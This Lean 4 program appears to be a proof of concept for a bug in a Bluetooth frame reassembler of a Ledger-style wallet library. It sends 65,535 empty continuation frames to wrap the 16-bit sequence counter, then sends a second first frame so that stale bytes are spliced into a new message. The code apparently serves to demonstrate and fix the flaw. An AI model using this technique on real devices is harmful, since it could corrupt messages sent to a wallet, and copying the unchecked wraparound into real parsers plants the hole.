import Winnow.Ledger.Framing
set_option compiler.ownership.check false
open Winnow.Ledger Winnow.Ledger.BluetoothFraming

/-- `BluetoothFraming.Reassembler.receive` accepts 3-byte zero-payload continuation frames
(`[0x05, seqHi, seqLo]`) while a message is in flight without advancing `buffer.size`.
With `nextSequence : UInt16`, 65,535 empty continuation frames wrap `nextSequence` back to
`0x0000`, allowing a second "first frame" to overwrite `expected` while keeping the stale
`buffer` bytes from the first message. -/
def main : IO Unit := do
  -- 1. First frame promises a 10-byte APDU and delivers 4 bytes ("ABCD").
  let f0 := ByteArray.mk #[tag, 0x00, 0x00, 0x00, 0x0A, 0x41, 0x42, 0x43, 0x44]
  let mut r : Reassembler := {}
  match r.receive f0 with
  | .error e => throw (IO.userError s!"f0 refused: {repr e}")
  | .ok (next, reply) =>
    r := next
    IO.println s!"after f0 (promises 10 bytes, sends 4): expected={r.expected}, buf.size={r.buffer.size}, nextSeq={r.nextSequence}, reply={reply.isSome}"
  -- 2. STITCH++ crash shape: 3-byte zero-payload continuation frame at seq 1.
  let empty1 := ByteArray.mk #[tag, 0x00, 0x01]
  match r.receive empty1 with
  | .error e => throw (IO.userError s!"empty1 refused: {repr e}")
  | .ok (next, reply) =>
    r := next
    IO.println s!"after empty continuation seq=1 (3 bytes): expected={r.expected}, buf.size={r.buffer.size}, nextSeq={r.nextSequence}, reply={reply.isSome}"
  -- 3. Send remaining zero-payload continuation frames seq=2..0xFFFF to wrap UInt16 back to 0.
  for seq in [2:0x10000] do
    let f := ByteArray.mk #[tag, (seq >>> 8).toUInt8, (seq &&& 0xFF).toUInt8]
    match r.receive f with
    | .error e => throw (IO.userError s!"empty seq={seq} refused: {repr e}")
    | .ok (next, _) => r := next
  IO.println s!"after 65,535 empty continuations: expected={r.expected}, buf.size={r.buffer.size}, nextSeq={r.nextSequence}"
  -- 4. Send a second seq=0 "first frame" promising 6 bytes ("EF"): expected shrinks 10 -> 6,
  --    while stale bytes "ABCD" remain prepended in buffer -> yields "ABCDEF" (never promised)!
  let fWrap := ByteArray.mk #[tag, 0x00, 0x00, 0x00, 0x06, 0x45, 0x46]
  match r.receive fWrap with
  | .error e => throw (IO.userError s!"fWrap refused: {repr e}")
  | .ok (next, reply) =>
    IO.println s!"after wrapped seq=0 (promises 6 bytes, sends 'EF'): expected={next.expected}, reply={reply.map (·.data.toList)}"
